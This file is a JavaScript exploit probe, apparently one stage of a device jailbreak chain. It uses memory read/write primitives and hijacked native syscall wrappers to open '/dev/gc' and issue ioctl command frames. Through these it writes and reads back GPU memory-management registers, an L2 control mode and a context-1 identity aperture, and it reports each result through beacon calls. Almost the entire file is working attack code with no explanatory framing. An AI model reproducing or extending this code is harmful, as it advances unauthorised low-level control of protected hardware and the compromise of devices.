// probe457 — context-1 identity aperture, register-only (no vmid1 access).
// The vmid0 system aperture at 0x80000000 is fatal (probe455/456 crashes).
// The audit's Probe B: 0x2840 GCVM_L2_CNTL mode 3 (0x00098701) + the context-1
// identity aperture 0x2852..0x2857 affects vmid1 only (our user IB / LOD DMA),
// not the vmid0 frame ring. This probe only programs and reads back the regs.
//   0x2852/53 = LOW  page 0
//   0x2854/55 = HIGH page 0x80000 (0x80000000>>12)
//   0x2856/57 = PHYS_OFFSET 0
// Rounds: 0 open | 1-7 program | 8-9 readback | 10 restore | 11 summary
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
const MEM_LO = 0x00144000, MEM_HI = 0x000000f8;
let P = 0, C = 0, ro = 0, fd = -1, fa = 0, fb = 0;
let mode = 0, high = 0;
function zero(f) { for (let i = 0; i < 72; i++) write8(f + i, 0); }
function writeframe(f, value) {
  zero(f);
  write32(f + 0x30, 0x80000000); write32(f + 0x34, 0x80000000); write32(f + 0x38, 0xc0001000); write32(f + 0x3c, 0);
  write32(f + 0x04, 0xc0033700); write32(f + 0x08, 0x00000200);
  write32(f + 0x0c, MEM_LO); write32(f + 0x10, MEM_HI); write32(f + 0x14, value);
  write32(f + 0x18, 0xc0001000); write32(f + 0x1c, 0);
}
function copyMemReg(f, dst) {
  zero(f);
  write32(f + 0x30, 0x80000000); write32(f + 0x34, 0x80000000); write32(f + 0x38, 0xc0011000);
  write32(f + 0x04, 0x80000000); write32(f + 0x08, 0xc0044000); write32(f + 0x0c, 0x00100002);
  write32(f + 0x10, MEM_LO); write32(f + 0x14, MEM_HI); write32(f + 0x18, dst); write32(f + 0x1c, 0);
}
function copyRegReg(f, src, dst) {
  zero(f);
  write32(f + 0x30, 0x80000000); write32(f + 0x34, 0x80000000); write32(f + 0x38, 0xc0011000);
  write32(f + 0x04, 0x80000000); write32(f + 0x08, 0xc0044000); write32(f + 0x0c, 0x00000000);
  write32(f + 0x10, src); write32(f + 0x14, 0); write32(f + 0x18, dst); write32(f + 0x1c, 0);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  C = malloc(8); ro = malloc(16); fa = malloc(72); fb = malloc(72);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.POC_ROUNDS = 12;
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function wirereg(value, reg) {
  writeframe(fa, value); copyMemReg(fb, reg);
  const t = native_context.targets;
  return [
    { rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, fa], tag: 'wa' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'ra' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: 'ca' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, fb], tag: 'wb' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'rb' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: 'cb' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function readreg(src) {
  copyRegReg(fa, src, 0x226e);
  const t = native_context.targets;
  return [
    { rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, fa], tag: 'cr' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'fr' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: 'cc' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'rr' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) return wirereg(0x00098701, 0x2840);
  if (R === 2) return wirereg(0x00000000, 0x2852);
  if (R === 3) return wirereg(0x00000000, 0x2853);
  if (R === 4) return wirereg(0x00080000, 0x2854);
  if (R === 5) return wirereg(0x00000000, 0x2855);
  if (R === 6) return wirereg(0x00000000, 0x2856);
  if (R === 7) return wirereg(0x00000000, 0x2857);
  if (R === 8) return readreg(0x2840);
  if (R === 9) return readreg(0x2854);
  if (R === 10) return wirereg(0x00080701, 0x2840);
  return [{ address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const val = () => Number((u64(ro) >> 8n) & 0xffffffffn);
  if (R === 0) { fd = n(v[1]); return false; }
  if (R === 8) { mode = val(); beacon('P457M', `0x2840=0x${mode.toString(16)}`); return false; }
  if (R === 9) { high = val(); beacon('P457H', `0x2854=0x${high.toString(16)}`); return false; }
  if (R === 11) { beacon('P457', `0x2840=0x${mode.toString(16)}|0x2854=0x${high.toString(16)}|ctx1=${mode === 0x98701 && high === 0x80000 ? 1 : 0}`); return false; }
  return false;
}
function poc_finish() {}
